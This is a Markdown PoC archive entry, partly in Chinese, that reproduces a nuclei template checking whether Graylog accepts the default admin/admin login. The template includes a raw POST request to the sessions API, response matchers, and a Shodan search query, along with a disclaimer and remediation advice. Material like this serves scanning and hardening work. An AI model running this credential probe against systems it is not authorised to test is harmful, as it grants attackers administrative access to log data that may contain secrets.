---
title: 'graylog-default-login: Graylog - Default Login'
cve: ''
severity: 高危
type: ''
vendor: graylog
product: Graylog
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/graylog-default-login.yaml
biupoc_url: https://poc.biu.life/ti/oSWOcU3tVJU2Z0EsUbsMlJ3GvrCeNA6oCC8WU1pZ5qHFLmijLdsjqDRvjAU832EkB8jNQu4oXhikRA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/graylog-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/graylog-default-login_29097
- https://community.graylog.org/t/graylog-5-2-default-login-admin/30861
- https://community.graylog.org/t/gray-log-default-username-and-password-not-working/8632
- https://www.truenas.com/community/threads/graylog-default-login-not-working.114600/
- https://go2docs.graylog.org/current/setting_up_graylog/web_interface.htm
- https://community.graylog.org/t/graylog-initial-setup/34018
- https://archivedocs.graylog.org/en/latest/pages/getting_started/web_console.html
- https://www.reddit.com/r/truenas/comments/qhz7lb/what_is_graylog_plugin_default_login/
---

# graylog-default-login: Graylog - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oSWOcU3tVJU2Z0EsUbsMlJ3GvrCeNA6oCC8WU1pZ5qHFLmijLdsjqDRvjAU832EkB8jNQu4oXhikRA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Graylog
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Graylog instance is accessible with default admin credentials (admin/admin). This provides full administrative access to the log management platform, including the ability to read all ingested logs, create inputs, configure pipelines, and manage users.

## PoC

```yaml
id: graylog-default-login

info:
  name: Graylog - Default Login
  author: PentesterTN
  severity: high
  description: |
    Graylog instance is accessible with default admin credentials (admin/admin). This provides full administrative access to the log management platform, including the ability to read all ingested logs, create inputs, configure pipelines, and manage users.
  impact: |
    An attacker with admin access to Graylog can read all collected log data which may contain credentials, API keys, internal IPs, and sensitive business information. They can also create new inputs to intercept future log data or modify pipelines to redirect/suppress logs.
  remediation: |
    Change the default root_password_sha2 in the Graylog server.conf configuration file. Use a strong, unique password for the admin account.
  reference:
    - https://docs.graylog.org/docs/server-conf
    - https://docs.graylog.org/docs/authentication
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
    cvss-score: 9.1
    cwe-id: CWE-798
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"Graylog"
  tags: default-login,graylog,logging

http:
  - raw:
      - |
        POST /api/system/sessions HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept: application/json
        X-Requested-By: nuclei

        {"username":"admin","password":"admin","host":"{{Hostname}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"session_id"'
          - '"valid_until"'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100863d2900e9cd4e7837e54f808e7fc891351edcde093ffb1e0f3d28e44cdd12eb022100fc83ce2073fbbf50e0aa0305c993fa16d2a2344c70b99372a8f22d2284832b36:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_graylog-default-login-graylog-default-login.yaml`](../../pocs/2026/2026_graylog-default-login-graylog-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/graylog-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/graylog-default-login_29097
- https://community.graylog.org/t/graylog-5-2-default-login-admin/30861
- https://community.graylog.org/t/gray-log-default-username-and-password-not-working/8632
- https://www.truenas.com/community/threads/graylog-default-login-not-working.114600/
- https://go2docs.graylog.org/current/setting_up_graylog/web_interface.htm
- https://community.graylog.org/t/graylog-initial-setup/34018
- https://archivedocs.graylog.org/en/latest/pages/getting_started/web_console.html
- https://www.reddit.com/r/truenas/comments/qhz7lb/what_is_graylog_plugin_default_login/
